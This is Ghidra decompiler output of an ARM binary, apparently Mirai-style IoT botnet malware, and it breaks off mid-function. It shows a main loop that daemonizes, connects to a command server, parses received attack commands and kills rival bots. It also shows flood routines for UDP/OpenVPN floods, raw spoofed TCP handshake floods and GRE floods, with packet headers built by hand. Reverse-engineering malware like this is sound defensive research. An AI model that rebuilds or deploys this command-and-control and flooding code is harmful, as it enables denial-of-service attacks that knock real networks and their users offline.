/*
 * Decompilato con Ghidra 11.4.3
 * Programma: S_armhf
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// Selezione automatica: 63 di 1052 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- main @ 00010234 ----

undefined4 main(int param_1,undefined4 *param_2)

{
  undefined1 uVar1;
  undefined1 uVar2;
  undefined4 uVar3;
  size_t sVar4;
  __pid_t _Var5;
  ssize_t sVar6;
  int extraout_r1;
  int extraout_r1_00;
  uint uVar7;
  uint uVar8;
  undefined4 *puVar9;
  sockaddr *__addr;
  uint *puVar10;
  uint uVar11;
  char *__s;
  int iVar12;
  int iVar13;
  int *piVar14;
  int *piVar15;
  int iVar16;
  ushort local_5f2;
  undefined4 local_5f0;
  undefined4 uStack_5ec;
  undefined4 local_5e8;
  undefined4 uStack_5e4;
  socklen_t local_5dc;
  undefined1 local_5d8;
  undefined1 local_5d7;
  void *local_5d4;
  undefined1 local_5d0;
  undefined4 local_5cc;
  char acStack_5c8 [32];
  sigset_t sStack_5a8;
  uint auStack_528 [32];
  uint auStack_4a8 [32];
  sockaddr local_428 [64];
  
  iVar13 = DAT_00010594;
  defend_binary();
  sigemptyset(&sStack_5a8);
  sigaddset(&sStack_5a8,2);
  sigprocmask(0,&sStack_5a8,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,(__sighandler_t)(DAT_00010598 + 0x10274));
  uVar3 = util_local_addr();
  puVar9 = *(undefined4 **)(iVar13 + 0x1024e + DAT_0001059c);
  *puVar9 = uVar3;
  __addr = *(sockaddr **)(iVar13 + 0x1024e + DAT_000105a0);
  uVar1 = DAT_0001058c._2_1_;
  uVar2 = DAT_0001058c._3_1_;
  __addr->sa_family = (undefined2)DAT_0001058c;
  __addr->sa_data[0] = uVar1;
  __addr->sa_data[1] = uVar2;
  *(undefined4 *)(__addr->sa_data + 2) = DAT_00010590;
  table_init();
  *(int *)(DAT_000105a4 + 0x1029e) = DAT_000105a8 + 0x102a0;
  ensure_single_instance();
  util_zero(acStack_5c8,0x20);
  if ((param_1 == 2) && (sVar4 = util_strlen((char *)param_2[1]), (int)sVar4 < 0x20)) {
    util_strcpy(acStack_5c8,param_2[1]);
    __s = (char *)param_2[1];
    sVar4 = util_strlen(__s);
    util_zero(__s,sVar4);
  }
  iVar13 = DAT_000105b0;
  iVar12 = DAT_000105ac + 0x102da;
  util_strcpy(*param_2,iVar12);
  prctl(0xf,iVar12);
  sVar4 = util_strlen((char *)(iVar13 + 0x102e4));
  write(1,(char *)(iVar13 + 0x102e4),sVar4);
  write(1,(void *)(DAT_000105b4 + 0x10304),1);
  signal(0x11,(__sighandler_t)0x1);
  _Var5 = fork();
  if (0 < _Var5) {
    return 0;
  }
  _Var5 = setsid();
  close(0);
  close(1);
  close(2);
  ioctl_keepalive();
  attack_init();
  puVar10 = (uint *)(DAT_000105b8 + 0x10342);
  iVar13 = 0;
LAB_00010342:
  while( true ) {
    do {
      memset(auStack_528,0,0x80);
      memset(auStack_4a8,0,0x80);
      uVar11 = *puVar10;
      if (uVar11 != 0xffffffff) {
        uVar7 = uVar11;
        if ((int)uVar11 < 0) {
          uVar7 = uVar11 + 0x1f;
        }
        auStack_528[(int)uVar7 >> 5] = 1 << (uVar11 & 0x1f);
      }
      piVar15 = (int *)(DAT_000105bc + 0x10384);
      if (*piVar15 == -1) {
        iVar12 = socket(2,1,0);
        *piVar15 = iVar12;
        if (iVar12 != -1) {
          uVar11 = fcntl64(iVar12,3,0);
          fcntl64(iVar12,4,uVar11 | 0x800);
          (**(code **)(DAT_000105c0 + 0x103ba))();
          iVar12 = *piVar15;
          *(undefined1 *)(DAT_000105c4 + 0x103c6) = 1;
          connect(iVar12,__addr,0x10);
        }
      }
      uVar8 = *(uint *)(DAT_000105c8 + 0x103da);
      uVar7 = 1 << (uVar8 & 0x1f);
      uVar11 = uVar8;
      if ((int)uVar8 < 0) {
        uVar11 = uVar8 + 0x1f;
      }
      iVar12 = (int)uVar11 >> 5;
      if (*(char *)(DAT_000105cc + 0x103dc) == '\0') {
        auStack_528[iVar12] = auStack_528[iVar12] | uVar7;
      }
      else {
        auStack_4a8[iVar12] = auStack_4a8[iVar12] | uVar7;
      }
      local_5e8 = 0;
      uStack_5e4 = 0;
      local_5f0 = 10;
      uStack_5ec = 0;
      uVar11 = *(uint *)(DAT_000105d0 + 0x10410);
      if ((int)*(uint *)(DAT_000105d0 + 0x10410) < (int)uVar8) {
        uVar11 = uVar8;
      }
      iVar12 = __select64(uVar11 + 1,auStack_528,auStack_4a8,0,&local_5f0);
    } while (iVar12 == -1);
    iVar16 = iVar13;
    if (iVar12 == 0) {
      local_428[0]._0_4_ = local_428[0]._0_4_ & 0xffff0000;
      iVar16 = iVar13 + 1;
      __aeabi_idivmod(iVar13,6);
      if (extraout_r1 == 0) {
        send(*(int *)(DAT_000105d4 + 0x1045e),local_428,2,0x4000);
      }
    }
    iVar12 = DAT_0001071c;
    uVar11 = *(uint *)(DAT_000105d8 + 0x1046a);
    if (uVar11 != 0xffffffff) {
      uVar7 = uVar11;
      if ((int)uVar11 < 0) {
        uVar7 = uVar11 + 0x1f;
      }
      if ((1 << (uVar11 & 0x1f) & auStack_528[(int)uVar7 >> 5]) != 0) {
        local_5dc = 0x10;
        accept(uVar11,local_428,&local_5dc);
        huawei_kill();
        nvr_scanner_kill();
        attack_kill_all();
        kill(-_Var5,9);
        exit(0);
      }
    }
    uVar11 = *(uint *)(DAT_000105dc + 0x104c4);
    iVar13 = iVar16;
    if (*(char *)(DAT_000105e0 + 0x104ca) == '\0') goto LAB_000105f0;
    *(char *)(DAT_000105e0 + 0x104ca) = '\0';
    uVar7 = uVar11;
    if ((int)uVar11 < 0) {
      uVar7 = uVar11 + 0x1f;
    }
    if ((1 << (uVar11 & 0x1f) & auStack_4a8[(int)uVar7 >> 5]) == 0) break;
    local_5dc = 0;
    local_428[0].sa_family = 4;
    local_428[0].sa_data[0] = '\0';
    local_428[0].sa_data[1] = '\0';
    getsockopt(uVar11,1,4,&local_5dc,(socklen_t *)local_428);
    iVar12 = DAT_000105e8;
    if (local_5dc == 0) {
      sVar4 = util_strlen(acStack_5c8);
      local_5f2 = CONCAT11(local_5f2._1_1_,(char)sVar4);
      piVar15 = (int *)(iVar12 + 0x1054c);
      uVar3 = util_local_addr();
      iVar12 = DAT_000105ec;
      *puVar9 = uVar3;
      send(*piVar15,(void *)(iVar12 + 0x1055e),4,0x4000);
      send(*piVar15,&local_5f2,1,0x4000);
      if ((byte)local_5f2 != 0) {
        send(*piVar15,acStack_5c8,(uint)(byte)local_5f2,0x4000);
      }
    }
    else {
      piVar15 = (int *)(DAT_000105e4 + 0x10520);
      close(*piVar15);
      *piVar15 = -1;
      uVar3 = rand_next();
      __aeabi_uidivmod(uVar3,10);
      sleep(extraout_r1_00 + 1);
    }
  }
  goto LAB_000104f4;
LAB_000105f0:
  if (uVar11 == 0xffffffff) goto LAB_00010342;
  uVar7 = uVar11;
  if ((int)uVar11 < 0) {
    uVar7 = uVar11 + 0x1f;
  }
  if ((1 << (uVar11 & 0x1f) & auStack_528[(int)uVar7 >> 5]) == 0) goto LAB_00010342;
  piVar15 = __errno_location();
  *piVar15 = 0;
  piVar14 = (int *)(iVar12 + 0x10628);
  sVar6 = recv(*piVar14,&local_5f2,2,0x4002);
  if (sVar6 != -1) {
    if (sVar6 == 0) goto LAB_000104f4;
    if (local_5f2 == 0) {
      recv(*piVar14,&local_5f2,2,0x4000);
      goto LAB_00010342;
    }
    local_5f2 = local_5f2 << 8 | local_5f2 >> 8;
    if (0x400 < local_5f2) {
      close(*piVar14);
      *piVar14 = -1;
    }
    iVar12 = DAT_00010720;
    *piVar15 = 0;
    sVar6 = recv(*(int *)(iVar12 + 0x10694),local_428,(uint)local_5f2,0x4002);
    if (sVar6 != -1) {
      if (sVar6 != 0) {
        recv(*(int *)(iVar12 + 0x10694),&local_5f2,2,0x4000);
        uVar7 = (local_5f2 & 0xff) << 8 | (uint)(local_5f2 >> 8);
        uVar11 = uVar7;
        if (1 < uVar7) {
          uVar11 = uVar7 - 2;
        }
        if (1 < uVar7) {
          uVar11 = uVar11 & 0xffff;
        }
        local_5f2 = (ushort)uVar11;
        recv(*(int *)(DAT_00010724 + 0x106cc),local_428,uVar11,0x4000);
        iVar12 = attack_parse(local_428,local_5f2,&local_5dc);
        if (iVar12 == 0) {
          attack_start(local_5dc,local_5d8,local_5d7,local_5d4,local_5d0,local_5cc);
          free(local_5d4);
        }
        goto LAB_00010342;
      }
      goto LAB_000104f4;
    }
  }
  if ((*piVar15 == 0xb) || (*piVar15 == 4)) goto LAB_00010342;
LAB_000104f4:
  teardown_connection();
  goto LAB_00010342;
}

// ---- deregister_tm_clones @ 0001079c ----
void deregister_tm_clones(void)

{
  return;
}

// ---- register_tm_clones @ 000107c0 ----
void register_tm_clones(void)

{
  return;
}

// ---- add_attack @ 00010844 ----

void add_attack(undefined1 param_1,undefined4 param_2)

{
  byte bVar1;
  int iVar2;
  undefined4 *puVar3;
  void *pvVar4;
  undefined4 *puVar5;
  byte *pbVar6;
  
  puVar3 = (undefined4 *)calloc(1,8);
  *(undefined1 *)(puVar3 + 1) = param_1;
  iVar2 = DAT_0001087c;
  *puVar3 = param_2;
  pbVar6 = (byte *)(iVar2 + 0x1085e);
  puVar5 = (undefined4 *)(DAT_00010880 + 0x10862);
  pvVar4 = realloc((void *)*puVar5,(*pbVar6 + 1) * 4);
  bVar1 = *pbVar6;
  *puVar5 = pvVar4;
  *pbVar6 = bVar1 + 1;
  *(undefined4 **)((int)pvVar4 + (uint)bVar1 * 4) = puVar3;
  return;
}

// ---- attack_init @ 00010884 ----

undefined4 attack_init(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  int iVar2;
  
  iVar2 = DAT_00010964 + 0x10890;
  uVar1 = *(undefined4 *)(iVar2 + DAT_00010968);
  add_attack(1,uVar1,param_3,uVar1,param_1,uVar1);
  add_attack(4,*(undefined4 *)(iVar2 + DAT_0001096c));
  add_attack(9,*(undefined4 *)(iVar2 + DAT_00010970));
  add_attack(2,*(undefined4 *)(iVar2 + DAT_00010974));
  add_attack(3,*(undefined4 *)(iVar2 + DAT_00010978));
  add_attack(5,*(undefined4 *)(iVar2 + DAT_0001097c));
  add_attack(6,*(undefined4 *)(iVar2 + DAT_00010980));
  add_attack(10,*(undefined4 *)(iVar2 + DAT_00010984));
  add_attack(7,*(undefined4 *)(iVar2 + DAT_00010988));
  add_attack(8,*(undefined4 *)(iVar2 + DAT_0001098c));
  add_attack(0xb,*(undefined4 *)(iVar2 + DAT_00010990));
  add_attack(0xd,*(undefined4 *)(iVar2 + DAT_00010994));
  add_attack(0xc,*(undefined4 *)(iVar2 + DAT_00010998));
  add_attack(0xe,*(undefined4 *)(iVar2 + DAT_0001099c));
  add_attack(0xf,*(undefined4 *)(iVar2 + DAT_000109a0));
  return 1;
}

// ---- attack_kill_all @ 000109a4 ----

void attack_kill_all(void)

{
  int iVar1;
  int *piVar2;
  
  iVar1 = 3;
  piVar2 = (int *)(DAT_000109c4 + 0x109b0);
  do {
    if (*piVar2 != 0) {
      kill(*piVar2,9);
    }
    iVar1 = iVar1 + -1;
    *piVar2 = 0;
    piVar2 = piVar2 + 1;
  } while (iVar1 != 0);
  return;
}

// ---- attack_start @ 000109c8 ----

void attack_start(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined1 param_5
                 ,undefined4 param_6)

{
  __pid_t _Var1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 uVar4;
  
  iVar3 = DAT_00010a54;
  uVar4 = param_4;
  _Var1 = fork();
  **(__pid_t **)(iVar3 + 0x109e2 + DAT_00010a58) = _Var1;
  if ((_Var1 == -1) || (0 < _Var1)) {
    return;
  }
  _Var1 = fork();
  **(__pid_t **)(iVar3 + 0x109e2 + DAT_00010a5c) = _Var1;
  if (_Var1 != -1) {
    if (_Var1 == 0) {
      sleep(param_1);
      _Var1 = getppid();
      kill(_Var1,9);
    }
    else {
      for (iVar3 = 0; iVar3 < (int)(uint)*(byte *)(DAT_00010a60 + 0x10a0e); iVar3 = iVar3 + 1) {
        puVar2 = *(undefined4 **)(*(int *)(DAT_00010a64 + 0x10a14) + iVar3 * 4);
        if (*(byte *)(puVar2 + 1) == param_2) {
          (*(code *)*puVar2)(param_3,param_4,param_5,param_6,uVar4);
          break;
        }
      }
      sleep(5);
    }
  }
  exit(0);
}

// ---- attack_get_opt_str @ 00010a68 ----

undefined4 attack_get_opt_str(uint param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  uint uVar1;
  
  uVar1 = 0;
  while( true ) {
    if (param_1 <= uVar1) {
      return param_4;
    }
    if (*(byte *)(param_2 + 1) == param_3) break;
    uVar1 = uVar1 + 1;
    param_2 = param_2 + 2;
  }
  return *param_2;
}

// ---- attack_get_opt_int @ 00010a88 ----

undefined4 attack_get_opt_int(void)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 in_r3;
  
  iVar1 = attack_get_opt_str();
  if (iVar1 != 0) {
    uVar2 = __isoc23_strtol(iVar1,0,10);
    return uVar2;
  }
  return in_r3;
}

// ---- attack_get_opt_ip @ 00010aa4 ----

in_addr_t attack_get_opt_ip(void)

{
  char *__cp;
  in_addr_t iVar1;
  in_addr_t in_r3;
  
  __cp = (char *)attack_get_opt_str();
  if (__cp != (char *)0x0) {
    iVar1 = inet_addr(__cp);
    return iVar1;
  }
  return in_r3;
}

// ---- attack_parse @ 00010ae4 ----

undefined4 attack_parse(uint *param_1,uint param_2,uint *param_3)

{
  byte bVar1;
  undefined2 *puVar2;
  void *pvVar3;
  undefined4 uVar4;
  undefined4 *puVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  undefined4 *puVar9;
  undefined1 *puVar10;
  undefined1 *puVar11;
  uint uVar12;
  
  if (3 < param_2) {
    uVar6 = *param_1;
    *param_3 = uVar6 << 0x18 | (uVar6 >> 8 & 0xff) << 0x10 | (uVar6 >> 0x10 & 0xff) << 8 |
               uVar6 >> 0x18;
    if ((param_2 != 4) && (*(char *)(param_3 + 1) = (char)param_1[1], param_2 != 5)) {
      uVar6 = (uint)*(byte *)((int)param_1 + 5);
      puVar9 = (undefined4 *)((int)param_1 + 6);
      *(byte *)((int)param_3 + 5) = *(byte *)((int)param_1 + 5);
      if ((uVar6 != 0) && (uVar12 = uVar6 * 5, uVar12 <= param_2 - 6)) {
        puVar2 = (undefined2 *)calloc(uVar6,0x18);
        uVar7 = 0;
        param_3[2] = (uint)puVar2;
        puVar5 = puVar9;
        do {
          uVar4 = *puVar5;
          uVar7 = uVar7 + 1;
          *(undefined4 *)(puVar2 + 8) = uVar4;
          *puVar2 = 2;
          *(undefined4 *)(puVar2 + 2) = uVar4;
          *(undefined1 *)(puVar2 + 10) = *(undefined1 *)(puVar5 + 1);
          puVar2 = puVar2 + 0xc;
          puVar5 = (undefined4 *)((int)puVar5 + 5);
        } while (uVar7 < uVar6);
        iVar8 = (param_2 - 6) + uVar6 * -5;
        if (iVar8 != 0) {
          bVar1 = *(byte *)((int)puVar9 + uVar12);
          *(byte *)(param_3 + 3) = bVar1;
          if (bVar1 != 0) {
            puVar10 = (undefined1 *)((int)puVar9 + uVar12 + 1);
            iVar8 = iVar8 + -1;
            pvVar3 = calloc((uint)bVar1,8);
            param_3[4] = (uint)pvVar3;
            for (uVar6 = 0; uVar6 < (byte)param_3[3]; uVar6 = uVar6 + 1) {
              if (iVar8 == 0) goto LAB_00010bb0;
              uVar12 = param_3[4];
              *(undefined1 *)(uVar12 + uVar6 * 8 + 4) = *puVar10;
              if (iVar8 == 1) goto LAB_00010bb0;
              uVar7 = (uint)(byte)puVar10[1];
              puVar11 = puVar10 + 2;
              if (iVar8 - 2U < uVar7) goto LAB_00010bb0;
              puVar10 = puVar11 + uVar7;
              iVar8 = (iVar8 - 2U) - uVar7;
              pvVar3 = calloc(uVar7 + 1,1);
              *(void **)(uVar12 + uVar6 * 8) = pvVar3;
              util_memcpy(pvVar3,puVar11,uVar7);
            }
          }
          return 0;
        }
LAB_00010bb0:
        free((void *)param_3[2]);
        free_opts(param_3[4],(char)param_3[3]);
      }
    }
  }
  return 0xffffffff;
}

// ---- attack_udp_openvpn @ 00010c44 ----

void attack_udp_openvpn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  ushort uVar2;
  ushort uVar3;
  int *piVar4;
  int __fd;
  uint uVar5;
  uint uVar6;
  int *piVar7;
  void *__buf;
  int iVar8;
  sockaddr local_48;
  sockaddr local_38;
  
  piVar4 = (int *)calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  if (uVar3 == 0xffff) {
    uVar3 = rand_next();
  }
  else {
    uVar3 = uVar3 << 8 | uVar3 >> 8;
  }
  iVar8 = 0;
  while( true ) {
    if ((int)param_1 <= iVar8) {
      __buf = (void *)(DAT_00010d28 + 0x10ca4);
      piVar1 = piVar4;
      do {
        do {
          piVar7 = piVar1;
          piVar1 = piVar4;
        } while (piVar7 == piVar4 + param_1);
        send(*piVar7,__buf,0x36,0x4000);
        piVar1 = piVar7 + 1;
      } while( true );
    }
    __fd = socket(2,2,0);
    piVar4[iVar8] = __fd;
    if (__fd == -1) break;
    local_48.sa_family = 2;
    local_48.sa_data[2] = '\0';
    local_48.sa_data[3] = '\0';
    local_48.sa_data[4] = '\0';
    local_48.sa_data[5] = '\0';
    local_48.sa_data._0_2_ = uVar3;
    bind(__fd,&local_48,0x10);
    local_38.sa_data._0_2_ = uVar2 << 8 | uVar2 >> 8;
    local_38.sa_family = 2;
    uVar6 = *(uint *)(param_2 + 0x10);
    if (*(byte *)(param_2 + 0x14) < 0x20) {
      uVar5 = rand_next();
      uVar6 = (uVar5 >> *(sbyte *)(param_2 + 0x14)) +
              (uVar6 << 0x18 | (uVar6 >> 8 & 0xff) << 0x10 | (uVar6 >> 0x10 & 0xff) << 8 |
              uVar6 >> 0x18);
      uVar6 = uVar6 * 0x1000000 | (uVar6 >> 8 & 0xff) << 0x10 | (uVar6 >> 0x10 & 0xff) << 8 |
              uVar6 >> 0x18;
    }
    iVar8 = iVar8 + 1;
    param_2 = param_2 + 0x18;
    local_38.sa_data._2_4_ = uVar6;
    connect(__fd,&local_38,0x10);
  }
  exit(1);
}

// ---- attack_handshake @ 00010d2c ----

void attack_handshake(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined2 uVar1;
  undefined4 uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  char cVar12;
  ushort uVar13;
  ushort uVar14;
  undefined2 uVar15;
  void *pvVar16;
  void *pvVar17;
  int iVar18;
  int __fd;
  int iVar19;
  undefined1 *puVar20;
  undefined4 *puVar21;
  int iVar22;
  int iVar23;
  uint uVar24;
  sockaddr *__addr;
  void *__buf;
  uint uVar25;
  uint __size;
  undefined1 *unaff_r11;
  longlong lVar26;
  longlong lVar27;
  int local_150 [2];
  sockaddr local_148;
  sockaddr sStack_138;
  undefined1 auStack_128 [20];
  ushort local_114;
  byte local_107;
  
  iVar23 = DAT_0001111c + 0x10d3c;
  pvVar16 = calloc(param_1,0x10);
  pvVar17 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  uVar13 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,1);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  bVar6 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar8 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar10 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar11 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar12 = attack_get_opt_int(param_3,param_4,1);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
    } while( true );
  }
  local_150[0] = 1;
  iVar19 = setsockopt(__fd,0,3,local_150,4);
  if (iVar19 == -1) {
    close(__fd);
    do {
      sleep(1);
    } while( true );
  }
  local_150[0] = 0;
  do {
    if ((int)param_1 <= local_150[0]) {
      uVar25 = iVar18 + 0x14;
      do {
        for (local_150[0] = 0; local_150[0] < (int)param_1; local_150[0] = local_150[0] + 1) {
          __buf = *(void **)((int)pvVar17 + local_150[0] * 4);
          if (uVar13 == 0xffff) {
            uVar15 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar15;
          }
          if (cVar12 != '\0') {
            rand_str((int)__buf + 0x28,iVar18);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar15 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar15;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar24 = *(uint *)((int)pvVar16 + local_150[0] * 0x10 + 4);
          *(uint *)((int)pvVar16 + local_150[0] * 0x10 + 4) = uVar24 + 1;
          *(uint *)((int)__buf + 0x18) = (uVar24 & 0xff) << 8 | uVar24 >> 8 & 0xff;
          uVar24 = *(uint *)((int)pvVar16 + local_150[0] * 0x10 + 8);
          *(uint *)((int)__buf + 0x1c) = (uVar24 & 0xff) << 8 | uVar24 >> 8 & 0xff;
          uVar15 = checksum_tcpudp(__buf,(int)__buf + 0x14,(uVar25 & 0xff) << 8 | uVar25 >> 8 & 0xff
                                   ,uVar25);
          *(undefined2 *)((int)__buf + 0x24) = uVar15;
          __addr = (sockaddr *)(local_150[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar18 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    while (iVar19 = socket(2,1,0), iVar19 != -1) {
      uVar25 = fcntl64(iVar19,3,0);
      fcntl64(iVar19,4,uVar25 | 0x800);
      local_148.sa_family = 2;
      iVar22 = local_150[0] * 0x18 + param_2;
      uVar25 = *(uint *)(iVar22 + 0x10);
      if (*(byte *)(iVar22 + 0x14) < 0x20) {
        uVar24 = rand_next();
        uVar25 = (uVar24 >> *(sbyte *)(local_150[0] * 0x18 + param_2 + 0x14)) +
                 (uVar25 << 0x18 | (uVar25 >> 8 & 0xff) << 0x10 | (uVar25 >> 0x10 & 0xff) << 8 |
                 uVar25 >> 0x18);
        uVar25 = uVar25 * 0x1000000 | (uVar25 >> 8 & 0xff) << 0x10 | (uVar25 >> 0x10 & 0xff) << 8 |
                 uVar25 >> 0x18;
      }
      local_148.sa_data._2_4_ = uVar25;
      if (uVar14 == 0xffff) {
        local_148.sa_data._0_2_ = rand_next();
      }
      else {
        local_148.sa_data._0_2_ = uVar14 << 8 | uVar14 >> 8;
      }
      connect(iVar19,&local_148,0x10);
      lVar26 = __time64(0);
      do {
        local_150[1] = 0x10;
        uVar25 = recvfrom(__fd,auStack_128,0x100,0x4000,&sStack_138,(socklen_t *)(local_150 + 1));
        uVar2 = local_148.sa_data._2_4_;
        uVar15 = local_148.sa_data._0_2_;
        iVar22 = local_150[0];
        if (uVar25 == 0xffffffff) {
          return;
        }
        if (((sStack_138.sa_data._2_4_ == local_148.sa_data._2_4_) && (0x28 < uVar25)) &&
           (local_114 == local_148.sa_data._0_2_)) {
          if ((local_107 & 0x12) == 0x12) {
            uVar25 = *(uint *)(unaff_r11 + 4);
            uVar1 = *(undefined2 *)(unaff_r11 + 2);
            *(undefined4 *)((int)pvVar16 + local_150[0] * 0x10) = local_148.sa_data._2_4_;
            uVar24 = uVar25 << 0x18 | (uVar25 >> 8 & 0xff) << 0x10 | (uVar25 >> 0x10 & 0xff) << 8 |
                     uVar25 >> 0x18;
            *(undefined2 *)((int)pvVar16 + local_150[0] * 0x10 + 0xe) = local_148.sa_data._0_2_;
            uVar25 = *(uint *)(unaff_r11 + 8);
            __size = iVar18 + 0x28;
            *(uint *)((int)pvVar16 + local_150[0] * 0x10 + 4) = uVar24;
            uVar25 = uVar25 << 0x18 | (uVar25 >> 8 & 0xff) << 0x10 | (uVar25 >> 0x10 & 0xff) << 8 |
                     uVar25 >> 0x18;
            *(undefined2 *)((int)pvVar16 + local_150[0] * 0x10 + 0xc) = uVar1;
            *(uint *)((int)pvVar16 + local_150[0] * 0x10 + 8) = uVar25;
            puVar20 = (undefined1 *)malloc(__size);
            unaff_r11 = puVar20 + 0x14;
            *(undefined1 **)((int)pvVar17 + iVar22 * 4) = puVar20;
            *puVar20 = 0x45;
            puVar20[1] = uVar3;
            *(ushort *)(puVar20 + 2) = (ushort)((__size & 0xff) << 8) | (ushort)(__size >> 8) & 0xff
            ;
            *(ushort *)(puVar20 + 4) = uVar13 << 8 | uVar13 >> 8;
            puVar20[8] = uVar4;
            if (cVar5 != '\0') {
              *(undefined2 *)(puVar20 + 6) = 0x40;
            }
            puVar20[9] = 6;
            puVar21 = *(undefined4 **)(iVar23 + DAT_00011120);
            *(undefined2 *)(puVar20 + 0x16) = uVar15;
            *(uint *)(puVar20 + 0x18) = uVar25;
            *(uint *)(puVar20 + 0x1c) = uVar24;
            *(undefined4 *)(puVar20 + 0xc) = *puVar21;
            *(undefined4 *)(puVar20 + 0x10) = uVar2;
            *(undefined2 *)(puVar20 + 0x14) = uVar1;
            *(ushort *)(puVar20 + 0x20) = *(ushort *)(puVar20 + 0x20) & 0xee0f | 0x1180;
            uVar15 = rand_next();
            *(undefined2 *)(puVar20 + 0x22) = uVar15;
            puVar20[0x21] =
                 bVar11 & 1 | (bVar10 & 1) << 1 | (bVar9 & 1) << 2 | (bVar8 & 1) << 3 |
                 (bVar7 & 1) << 4 | (bVar6 & 1) << 5 | puVar20[0x21] & 0xc0;
            rand_str(puVar20 + 0x28,iVar18);
            goto LAB_000110f6;
          }
          if ((local_107 & 5) != 0) break;
        }
        lVar27 = __time64(0);
      } while ((int)((ulonglong)(lVar27 - lVar26) >> 0x20) <
               (int)(uint)((uint)(lVar27 - lVar26) < 0xb));
      close(iVar19);
    }
LAB_000110f6:
    local_150[0] = local_150[0] + 1;
  } while( true );
}

// ---- attack_gre_ip @ 00011124 ----

void attack_gre_ip(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  char cVar5;
  ushort uVar6;
  ushort uVar7;
  short sVar8;
  undefined2 uVar9;
  void *pvVar10;
  uint uVar11;
  uint uVar12;
  int __fd;
  int iVar13;
  undefined4 uVar14;
  undefined1 *puVar15;
  sockaddr *__addr;
  uint uVar16;
  void *__buf;
  uint uVar17;
  int iVar18;
  ushort local_48;
  int local_2c [2];
  
  iVar18 = DAT_000113ec + 0x11136;
  pvVar10 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar11 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar12 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1);
  cVar5 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0x19,**(undefined4 **)(iVar18 + DAT_000113f0));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar13 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar13 != -1) {
      uVar17 = uVar12 & 0xffff;
      local_48 = (ushort)uVar11;
      iVar13 = 0;
      while (iVar13 < (int)param_1) {
        local_2c[0] = iVar13;
        puVar15 = (undefined1 *)calloc(0x5e6,4);
        puVar15[1] = uVar1;
        *(ushort *)(puVar15 + 2) =
             (ushort)((uVar17 + 0x34 & 0xff) << 8) | (ushort)(uVar17 + 0x34 >> 8) & 0xff;
        *(undefined1 **)((int)pvVar10 + iVar13 * 4) = puVar15;
        puVar15[8] = uVar2;
        *puVar15 = 0x45;
        *(ushort *)(puVar15 + 4) = (ushort)((uVar11 & 0xff) << 8) | local_48 >> 8;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar15 + 6) = 0x40;
        }
        puVar15[9] = 0x2f;
        *(int *)(puVar15 + 0xc) = iVar18;
        puVar15[0x19] = uVar1;
        puVar15[0x20] = uVar2;
        *(undefined4 *)(puVar15 + 0x10) = *(undefined4 *)(iVar13 * 0x18 + param_2 + 0x10);
        *(undefined2 *)(puVar15 + 0x16) = 8;
        puVar15[0x18] = 0x45;
        *(ushort *)(puVar15 + 0x1a) =
             (ushort)((uVar17 + 0x1c & 0xff) << 8) | (ushort)(uVar17 + 0x1c >> 8) & 0xff;
        uVar16 = ~(uVar11 & 0xffff);
        *(ushort *)(puVar15 + 0x1c) = (ushort)((uVar16 & 0xff) << 8) | (ushort)(uVar16 >> 8) & 0xff;
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar15 + 0x1e) = 0x40;
        }
        puVar15[0x21] = 0x11;
        iVar13 = rand_next();
        *(int *)(puVar15 + 0x24) = iVar13;
        if (cVar5 == '\0') {
          iVar13 = 0x3ff - iVar13;
        }
        else {
          iVar13 = *(int *)(puVar15 + 0x10);
        }
